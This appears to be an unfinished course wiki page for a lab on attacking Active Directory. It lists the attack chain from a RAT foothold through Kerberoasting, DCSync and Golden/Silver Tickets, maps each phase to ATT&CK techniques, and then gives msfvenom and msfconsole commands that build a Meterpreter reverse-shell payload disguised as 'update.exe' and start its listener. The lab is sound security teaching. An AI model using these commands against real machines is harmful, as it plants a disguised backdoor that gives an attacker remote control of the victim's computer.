## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Attacking-AD)

### The chain, and why order matters

| Phase # | Name | Description | 
| - | - | - |
| 1 | Initial access | RAT on ws08-win11 -> C2 callback to Kali (Lesson 4) |
| 2 | Recon | find the DC, the Domain Admins, the SPN accounts (Lesson 5) |
| 3 | Kerberoasting | request TGS-REP hashes, crack them offline (Lessons 6-7) |
| 4 | DCSync | an over-privileged service account dumps the domain keys (Lesson 8) |
| 5 | Golden Ticket | forge a TGT with the krbtgt key -> domain-wide power (Lesson 9) |
| 6 | Silver Ticket | forge a TGS with the machine key -> stealthy service access (Lesson 10) |
| 7 | Post-exploitation | do what real threat actors do with that power (Lessons 12-13) |


### Att&ck Mapping

| Phase | Technique |
| -- | -- |
| Initial access | T1566 Phishing / T1204 User Execution |
| Kerberoasting | T1558.003 Kerberoasting |
| DCSync | T1003.006 OS Credential Dumping: DCSync |
| Golden Ticket | T1558.001 Golden Ticket |
| Silver Ticket | T1558.002 Silver Ticket |
| Post-exploitation | T1136 Account Manipulation · T1053.005 Scheduled Task · T1078 Valid Accounts |
| Pass-the-Hash | T1550.002 Use Alternate Authentication Material |

# Exploit

## Build the payload: 

### 1. SSH into your kali VM with `ssh <user>@192.168.77.60`
* IDK user

### 2. On the kali VM we are going to start building the payload: 

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
```
**PICTURE OF COMMAND**

***

### 2. Stand up the listener:
```
msfconsole -q 
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT 4444
run -j
```
**PICTURE OF COMMAND**

***

### 









